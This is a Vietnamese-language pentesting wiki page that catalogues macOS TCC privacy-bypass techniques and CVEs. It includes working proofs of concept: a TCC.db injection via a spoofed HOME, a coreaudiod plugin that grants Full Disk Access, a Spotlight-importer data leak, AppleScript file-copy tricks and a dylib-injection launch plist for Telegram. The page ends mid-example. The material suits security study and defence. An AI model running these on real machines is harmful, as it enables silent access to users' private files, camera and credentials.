# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Các cách vượt qua TCC trên macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Để tìm hiểu về nơi lưu trữ các quyền TCC và cách xác định ứng dụng gửi/nhận trong Automation, hãy xem [tổng quan về TCC trên macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Theo chức năng

### <span class="translation-source-anchor" id="write-bypass"></span>Vượt qua hạn chế ghi

Đây không phải là cách vượt qua, mà chỉ là cách TCC hoạt động: **Nó không bảo vệ khỏi việc ghi**. Nếu Terminal **không có quyền đọc Màn hình nền của người dùng, thì ứng dụng vẫn có thể ghi vào đó**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

**Thuộc tính mở rộng `com.apple.macl`** được thêm vào **tệp** mới để cấp cho **ứng dụng tạo ra tệp** quyền đọc tệp đó.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Clickjacking TCC

Có thể **đặt một cửa sổ phủ lên lời nhắc TCC** để khiến người dùng **chấp nhận** mà không nhận ra. Bạn có thể tìm thấy bản PoC trong [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Yêu cầu TCC bằng tên tùy ý

Kẻ tấn công có thể **tạo ứng dụng với bất kỳ tên nào** (ví dụ: Finder, Google Chrome...) trong **`Info.plist`** và khiến ứng dụng đó yêu cầu quyền truy cập vào một vị trí được TCC bảo vệ. Người dùng sẽ nghĩ rằng ứng dụng hợp pháp đang yêu cầu quyền truy cập này.\
Ngoài ra, có thể **xóa ứng dụng hợp pháp khỏi Dock và đặt ứng dụng giả mạo vào đó**, để khi người dùng nhấp vào ứng dụng giả mạo (có thể dùng cùng biểu tượng), ứng dụng này gọi ứng dụng hợp pháp, yêu cầu quyền TCC và thực thi phần mềm độc hại, khiến người dùng tin rằng ứng dụng hợp pháp đã yêu cầu quyền truy cập đó.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Thông tin thêm và PoC tại:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Vượt qua hạn chế SSH

Theo mặc định, truy cập qua **SSH từng có quyền "Truy cập toàn bộ ổ đĩa"**. Để tắt quyền này, bạn cần để SSH trong danh sách nhưng ở trạng thái tắt (xóa khỏi danh sách sẽ không gỡ bỏ các quyền đó):<sup>[[2]](#references)</sup>

![Yêu cầu TCC bằng tên tùy ý - Vượt qua hạn chế SSH: Theo mặc định, truy cập qua SSH từng có quyền "Truy cập toàn bộ ổ đĩa". Để tắt quyền này, bạn cần để SSH trong danh sách nhưng ở trạng thái tắt (xóa khỏi danh sách...](<../../../../../images/image (1077).png>)

Tại đây, bạn có thể tìm thấy ví dụ về cách một số **phần mềm độc hại đã vượt qua được biện pháp bảo vệ này**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Lưu ý rằng hiện nay, để có thể bật SSH, bạn cần cấp quyền **Truy cập toàn bộ ổ đĩa**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Xử lý phần mở rộng - CVE-2022-26767

Thuộc tính **`com.apple.macl`** được cấp cho các tệp để cấp cho **một ứng dụng cụ thể quyền đọc tệp đó.** Thuộc tính này được đặt khi **kéo\&thả** tệp lên ứng dụng, hoặc khi người dùng **bấm đúp** vào tệp để mở bằng **ứng dụng mặc định**.

Do đó, người dùng có thể **đăng ký một ứng dụng độc hại** để xử lý mọi phần mở rộng rồi gọi Launch Services để **mở** bất kỳ tệp nào (nhờ vậy ứng dụng độc hại sẽ được cấp quyền đọc tệp đó).<sup>[[23]](#references)</sup>

### iCloud

Quyền entitlement **`com.apple.private.icloud-account-access`** cho phép giao tiếp với dịch vụ XPC **`com.apple.iCloudHelper`** , dịch vụ này sẽ **cung cấp token iCloud**.

**iMovie** và **Garageband** có quyền entitlement này cùng những quyền khác cho phép điều đó.

Để biết thêm **thông tin** về cách khai thác quyền entitlement này để **lấy token iCloud** , hãy xem bài nói chuyện: [**#OBTS v5.0: "What Happens on your Mac, Stays on Apple's iCloud?!" - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Rò rỉ dữ liệu qua tên thông báo Darwin từ trình nhập Spotlight

Trình nhập Spotlight có thể đọc tệp mà Spotlight chuyển cho lệnh gọi lại `GetMetadataForFile`, ngay cả khi một tiến trình thông thường không có quyền Truy cập Toàn bộ Ổ đĩa không thể đọc tệp đó. Không giống [tiêm mã vào một tiến trình được TCC cấp quyền](../macos-tcc-credential-and-data-theft.md), cách này đòi hỏi phải có quyền truy cập cục bộ đủ để cài đặt trình nhập và phải có sự kiện lập chỉ mục Spotlight tương ứng. Trình nhập chạy trong sandbox, nhưng thông báo Darwin chỉ có tên vẫn có thể mang byte đến một trình lắng nghe bên ngoài sandbox đó. Đây là một kênh rò rỉ dữ liệu, không phải con đường để đạt quyền root hay truy cập tùy ý vào tệp từ trình nhập.<sup>[[24]](#references)</sup>

Khai báo loại tệp mục tiêu trong `CFBundleDocumentTypes` → `LSItemContentTypes` của `Info.plist` của trình nhập, sau đó cài đặt gói vào `~/Library/Spotlight/` hoặc `Contents/Library/Spotlight/` của một ứng dụng. Kiểm tra đăng ký bằng `mdimport -L`. Phần [trình nhập Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) trình bày vị trí đặt gói và cách khớp loại tệp. Trình nhập chỉ nhận các tệp mà Spotlight chọn cho nó; thông thường, trình nhập hiện có sẽ được ưu tiên. Trên macOS 26 Tahoe, trong các thử nghiệm được báo cáo, `mdimport -i` không đáng tin cậy trong việc buộc lập chỉ mục đệ quy ngay lập tức, trong khi `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` yêu cầu nhập lại các UTI mà trình nhập đó khai báo.<sup>[[24]](#references)</sup>

Để kiểm tra kênh, hãy khởi chạy một trình lắng nghe bên ngoài sandbox bằng `notifyutil -w TEST_TEST_TEST`, sau đó gửi thông báo bằng `CFNotificationCenterGetDarwinNotifyCenter()` với đối tượng `NULL` và `userInfo`. Không giống thông báo phân tán có payload `userInfo`, thông báo Darwin chỉ có tên. Với dữ liệu nhị phân, hãy đăng ký trình lắng nghe bên ngoài cho các tên dạng thập phân từ `0` đến `255` bằng `notify_register_dispatch`; ánh xạ mỗi đăng ký của lệnh gọi lại với giá trị byte tương ứng. Trong `GetMetadataForFile`, chỉ đọc `pathToFile` do Spotlight cung cấp và gửi từng byte dưới dạng tên thông báo thập phân:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Trình lắng nghe khôi phục chuỗi byte thay vì tự đọc tệp được TCC bảo vệ. PoC đã công bố khôi phục được 64 byte đầu tiên của `knowledgeC.db` từ Terminal không có quyền Truy cập Toàn bộ Ổ đĩa, trong khi SIP được bật trên macOS 26. Đây là kênh băng thông thấp, không phải phương pháp sao chép hàng loạt đáng tin cậy: Spotlight có thể không lập chỉ mục hoặc lập chỉ mục lại tệp mục tiêu, và các phiên bản trình nhập chạy đồng thời có thể làm xen kẽ các luồng thông báo. Xem [Gỡ lỗi và vượt qua sandbox của macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) để biết các cơ chế khác vượt qua ranh giới sandbox.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Tự động hóa

Một ứng dụng có quyền **`kTCCServiceAppleEvents`** sẽ có thể **điều khiển các ứng dụng khác**. Điều này có nghĩa là ứng dụng đó có thể **lạm dụng các quyền được cấp cho những ứng dụng khác**.<sup>[[2]](#references)</sup>

Để biết thêm thông tin về AppleScript, hãy xem:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Ví dụ: nếu một ứng dụng có **quyền Tự động hóa đối với `iTerm`**, chẳng hạn trong ví dụ này, **`Terminal`** có quyền truy cập vào iTerm:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Đối với iTerm

Terminal, dù không có FDA, vẫn có thể gọi iTerm, ứng dụng có quyền đó, và dùng nó để thực hiện các hành động:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Đối với Finder

Hoặc nếu một ứng dụng có quyền truy cập vào Finder, ứng dụng đó có thể chạy một tập lệnh như sau:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Theo hành vi của ứng dụng

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Tiến trình nền **daemon tccd** ở không gian người dùng đã sử dụng biến **môi trường** **`HOME`** để truy cập cơ sở dữ liệu TCC của người dùng tại: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Theo [bài đăng này trên Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) và vì tiến trình nền TCC chạy thông qua `launchd` trong miền của người dùng hiện tại, nên có thể **kiểm soát tất cả các biến môi trường** được truyền cho tiến trình này.<sup>[[19]](#references)</sup>\
Do đó, **kẻ tấn công có thể đặt biến môi trường `$HOME`** trong **`launchctl`** để trỏ đến một **thư mục** **do mình kiểm soát**, **khởi động lại** tiến trình nền **TCC** , sau đó **sửa đổi trực tiếp cơ sở dữ liệu TCC** để tự cấp cho mình **mọi quyền TCC hiện có** mà không cần hỏi người dùng cuối.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Ghi chú

Ghi chú có quyền truy cập vào các vị trí được TCC bảo vệ, nhưng ghi chú mới tạo lại được **lưu ở một vị trí không được bảo vệ**. Vì vậy, kẻ tấn công có thể yêu cầu Ghi chú sao chép một tệp được bảo vệ vào ghi chú, rồi truy cập dữ liệu thu được từ vị trí không được bảo vệ:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Chuyển vị trí

Tệp nhị phân `/usr/libexec/lsd` cùng thư viện `libsecurity_translocate` có quyền `com.apple.private.nullfs_allow`, cho phép nó tạo điểm gắn kết **nullfs** , đồng thời có quyền `com.apple.private.tcc.allow` với **`kTCCServiceSystemPolicyAllFiles`** để truy cập mọi tệp.

Có thể thêm thuộc tính cách ly vào "Library", gọi dịch vụ XPC **`com.apple.security.translocation`** , sau đó dịch vụ sẽ ánh xạ Library tới **`$TMPDIR/AppTranslocation/d/d/Library`** , nơi có thể **truy cập** mọi tài liệu bên trong Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Cuộc đua symlink trong FileProvider

Các ứng dụng giao việc thao tác tệp cho một **trình trợ giúp có đặc quyền** (ở đây là **`fileproviderd`** / `Files.app`) sẽ sao chép hoặc di chuyển các mục **thay mặt người dùng**, nên thao tác sao chép chạy với đặc quyền của trình trợ giúp thay vì của ứng dụng gọi.

Jamf Threat Labs cho thấy có thể tạo **điều kiện đua** trong bước xác thực symlink trước khi thao tác: thay vì đặt symlink ở thành phần đường dẫn **cuối cùng** (vốn được kiểm tra), kẻ tấn công thay thế một thư mục **trung gian** trong đường dẫn **sau khi quá trình sao chép đã bắt đầu**. Sau đó, trình trợ giúp có đặc quyền đi theo liên kết do kẻ tấn công kiểm soát và đọc/ghi vào các vị trí được TCC bảo vệ **mà không hề hiển thị lời nhắc**.<sup>[[5]](#references)</sup>

Các thư mục **không** được bảo vệ bằng UUID ngẫu nhiên trong đường dẫn (ví dụ `~/Library/Mobile Documents/com~apple~CloudDocs`) là mục tiêu dễ tấn công nhất, vì kẻ tấn công có thể đoán trước toàn bộ đường dẫn để tạo điều kiện đua.

> [!TIP]
> Đây là mẫu tổng quát cần tìm: **bất kỳ tiến trình có đặc quyền nào phân giải một đường dẫn nhiều lần** (kiểm tra rồi sử dụng, hoặc `rename()`/`copyfile()` phân giải riêng nguồn và đích) đều có thể bị tấn công tranh chấp bằng cách tráo một thư mục ở giữa đường dẫn. Chỉ `O_NOFOLLOW_ANY`, `openat()` trên FD của thư mục đã mở, hoặc `realpath()` + xác thực lại mới thực sự đóng được kẽ hở.

Tìm hiểu thêm trong [**bài phân tích của Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

Có thể biên dịch `libsqlite3` với `SQLITE_ENABLE_SQLLOG`, bổ sung một hook ghi nhật ký được điều khiển bằng biến môi trường ([`test_sqllog.c` của dự án gốc](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – với **mọi cơ sở dữ liệu được mở**, một **bản sao của tệp cơ sở dữ liệu** cùng nhật ký các câu lệnh SQL sẽ được ghi vào `path` (thư mục này phải tồn tại từ trước).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – tạo **bản sao mới mỗi lần** mở/gắn một DB, thay vì dùng lại bản sao cũ.
- **`SQLITE_SQLLOG_CONDITIONAL`** – chỉ ghi nhật ký một kết nối nếu có tệp `<database>-sqllog` nằm cạnh DB chính.

Nếu có thể chèn biến này vào một tiến trình có **FDA** và mở các cơ sở dữ liệu SQLite, tiến trình đó sẽ thoải mái **sao chép các cơ sở dữ liệu được bảo vệ này** vào một thư mục do bạn kiểm soát. Vì tên tệp đích được lấy từ dữ liệu do kẻ tấn công kiểm soát, một **symlink được đặt sẵn tại đích** sẽ biến cùng một thủ thuật thành **khả năng ghi tệp tùy ý** với đặc quyền của tiến trình đích.

### **SQLITE_AUTO_TRACE**

Nếu đặt biến môi trường **`SQLITE_AUTO_TRACE`** , thư viện **`libsqlite3.dylib`** sẽ bắt đầu **ghi nhật ký** mọi truy vấn SQL. Nhiều ứng dụng sử dụng thư viện này, nên có thể ghi nhật ký mọi truy vấn SQLite của chúng.<sup>[[22]](#references)</sup>

Một số ứng dụng Apple sử dụng thư viện này để truy cập thông tin được TCC bảo vệ.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Săn tìm các thao tác ghi tệp do biến môi trường điều khiển

Hai mục trước là những ví dụ của cùng một kỹ thuật tổng quát, và đáng để săn tìm thêm: **các framework được nạp vào ứng dụng có đặc quyền TCC thường cung cấp biến môi trường gỡ lỗi/ghi nhật ký khiến tiến trình tạo tệp tại đường dẫn do bên gọi kiểm soát**.

Quy trình tìm kiếm:

1. Chọn một mục tiêu có FDA hoặc một quyền TCC hấp dẫn khác (`Music`, `TV`, `Terminal`, tác nhân MDM...) rồi liệt kê các framework mà ứng dụng liên kết tới (`otool -L`, `vmmap`).
2. Tìm các chuỗi `getenv` trong những framework đó: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Đặt các biến ứng viên bằng `launchctl setenv NAME /path/you/control`, khởi chạy ứng dụng rồi theo dõi hoạt động của nó trên hệ thống tệp bằng `fs_usage -w -f filesys <pid>` hoặc `sudo fs_usage | grep <path>`.
4. Nếu tiến trình **tạo hoặc đổi tên** một tệp trong thư mục của bạn, bạn đã có một thủ thuật ghi tệp: trỏ đích đến một symlink (hoặc tranh thủ tráo một thư mục trung gian, như trong CVE-2024-44131 ở trên) để chuyển hướng thao tác tới `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Có hai điều hạn chế khả năng này. Thứ nhất, **các biến `DYLD_*` bị bỏ qua đối với các tệp nhị phân dùng hardened runtime** trừ khi ứng dụng đi kèm [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) entitlement ("một giá trị Boolean cho biết liệu ứng dụng có thể bị ảnh hưởng bởi các biến môi trường của dynamic linker hay không, mà bạn có thể dùng để chèn mã vào tiến trình của ứng dụng") — xem thêm [Notarization: hardened runtime](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Thứ hai, Apple loại bỏ từng biến gỡ lỗi của framework khi chúng được báo cáo, vì vậy một biến hoạt động trên một bản macOS thường sẽ biến mất ở bản kế tiếp. Nếu một ứng dụng âm thầm từ chối khởi chạy sau khi bạn đặt biến này, hãy xem như biến đó đã bị lọc.<sup>[[7]](#references)[[8]](#references)</sup>

Xem [Chiếm quyền Dyld trên macOS & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) để biết thủ thuật tương tự với các biến của trình liên kết.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Máy tính để bàn từ xa của Apple

Với quyền root, bạn có thể bật dịch vụ này và **tác tử ARD sẽ có toàn quyền truy cập ổ đĩa** , khi đó người dùng có thể lạm dụng dịch vụ để khiến nó sao chép một **cơ sở dữ liệu TCC của người dùng** mới.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Theo **NFSHomeDirectory**

TCC sử dụng cơ sở dữ liệu trong thư mục HOME của người dùng để kiểm soát quyền truy cập vào các tài nguyên dành riêng cho người dùng tại **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Do đó, nếu người dùng khởi động lại được TCC với biến môi trường $HOME trỏ đến một **thư mục khác**, họ có thể tạo một cơ sở dữ liệu TCC mới tại **/Library/Application Support/com.apple.TCC/TCC.db** và lừa TCC cấp bất kỳ quyền TCC nào cho bất kỳ ứng dụng nào.

> [!TIP]
> Lưu ý rằng Apple dùng cài đặt được lưu trong hồ sơ người dùng, tại thuộc tính **`NFSHomeDirectory`** , làm **giá trị của `$HOME`**; vì vậy, nếu bạn chiếm được một ứng dụng có quyền sửa đổi giá trị này (**`kTCCServiceSystemPolicySysAdminFiles`**), bạn có thể **vũ khí hóa** tùy chọn này để vượt qua TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Tiện ích thư mục](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

**POC đầu tiên** sử dụng [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) và [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) để sửa đổi thư mục **HOME** của người dùng.

1. Lấy một blob _csreq_ cho ứng dụng mục tiêu.
2. Đặt một tệp _TCC.db_ giả có quyền truy cập cần thiết và blob _csreq_ .
3. Xuất mục nhập Directory Services của người dùng bằng [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Sửa đổi mục nhập Directory Services để thay đổi thư mục nhà của người dùng.
5. Nhập mục nhập Directory Services đã sửa đổi bằng [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Dừng _tccd_ của người dùng rồi khởi động lại tiến trình.

POC thứ hai sử dụng **`/usr/libexec/configd`** , vốn có `com.apple.private.tcc.allow` với giá trị `kTCCServiceSystemPolicySysAdminFiles`.\
Có thể chạy **`configd`** với tùy chọn **`-t`** ; kẻ tấn công có thể chỉ định một **Bundle tùy chỉnh để tải**. Do đó, khai thác này **thay thế** phương thức **`dsexport`** và **`dsimport`** dùng để thay đổi thư mục nhà của người dùng bằng cách **chèn mã vào `configd`**.

Để biết thêm thông tin, hãy xem [**báo cáo gốc**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Thông qua chèn mã vào tiến trình

Có nhiều kỹ thuật khác nhau để chèn mã vào một tiến trình và lạm dụng các quyền TCC của tiến trình đó:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Ngoài ra, kỹ thuật chèn mã vào tiến trình phổ biến nhất được phát hiện để vượt qua TCC là thông qua **plugin (nạp thư viện)**.\
Plugin là mã bổ sung, thường ở dạng thư viện hoặc plist, sẽ được **ứng dụng chính nạp** và thực thi trong ngữ cảnh của ứng dụng đó. Do đó, nếu ứng dụng chính có quyền truy cập vào các tệp bị TCC hạn chế (thông qua quyền đã được cấp hoặc entitlement), thì **mã tùy chỉnh cũng sẽ có quyền đó**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Tiện ích Thư mục

Ứng dụng `/System/Library/CoreServices/Applications/Directory Utility.app` có entitlement **`kTCCServiceSystemPolicySysAdminFiles`**, nạp các plugin có phần mở rộng **`.daplug`** và **không bật hardened runtime** .

Để khai thác CVE này, **`NFSHomeDirectory`** được **thay đổi** (lạm dụng entitlement trước đó) để **chiếm quyền kiểm soát cơ sở dữ liệu TCC của người dùng** và vượt qua TCC.

Để biết thêm thông tin, hãy xem [**báo cáo gốc**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Tệp nhị phân **`/usr/sbin/coreaudiod`** có các entitlement `com.apple.security.cs.disable-library-validation` và `com.apple.private.tcc.manager`. Entitlement đầu tiên **cho phép chèn mã** , còn entitlement thứ hai cấp quyền **quản lý TCC**.

Tệp nhị phân này cho phép nạp **plugin của bên thứ ba** từ thư mục `/Library/Audio/Plug-Ins/HAL`. Do đó, có thể **nạp plugin và lạm dụng các quyền TCC** bằng PoC này:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Để biết thêm thông tin, hãy xem [**báo cáo gốc**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plugin Device Abstraction Layer (DAL)

Các ứng dụng hệ thống mở luồng camera thông qua Core Media I/O (ứng dụng có **`kTCCServiceCamera`**) sẽ nạp **các plugin này vào tiến trình** ; chúng nằm trong `/Library/CoreMediaIO/Plug-Ins/DAL` (không bị SIP hạn chế).

Chỉ cần đặt ở đó một thư viện có **hàm khởi tạo** thông thường là có thể **chèn mã**.

Một số ứng dụng của Apple dễ bị tấn công theo cách này.

### Firefox

Ứng dụng Firefox có các entitlement `com.apple.security.cs.disable-library-validation` và `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Để biết thêm thông tin về cách dễ dàng khai thác lỗi này, hãy [**xem báo cáo gốc**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Tệp nhị phân `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` có các entitlement **`com.apple.private.tcc.allow`** và **`com.apple.security.get-task-allow`**, cho phép chèn mã vào tiến trình và sử dụng các quyền TCC.

### CVE-2023-26818 - Telegram

Telegram có các quyền **`com.apple.security.cs.allow-dyld-environment-variables`** và **`com.apple.security.cs.disable-library-validation`**, vì vậy có thể lợi dụng ứng dụng này để **truy cập vào các quyền của nó** , chẳng hạn như ghi hình bằng camera. Bạn có thể [**tìm thấy payload trong bài phân tích**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Lưu ý rằng để dùng biến môi trường tải thư viện, một **plist tùy chỉnh** đã được tạo để chèn thư viện này và dùng **`launchctl`** để khởi chạy nó:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Thông qua lệnh open

Có thể gọi **`open`** ngay cả khi đang ở trong sandbox

### <span class="translation-source-anchor" id="terminal-scripts"></span>Tập lệnh Terminal

Việc cấp **Quyền truy cập toàn bộ ổ đĩa (FDA)** cho Terminal khá phổ biến, ít nhất là trên máy tính của những người làm công nghệ. Và có thể dùng Terminal để gọi các tập lệnh **`.terminal`** .

Các tập lệnh **`.terminal`** là các tệp plist như ví dụ này, trong đó lệnh cần thực thi nằm ở khóa **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
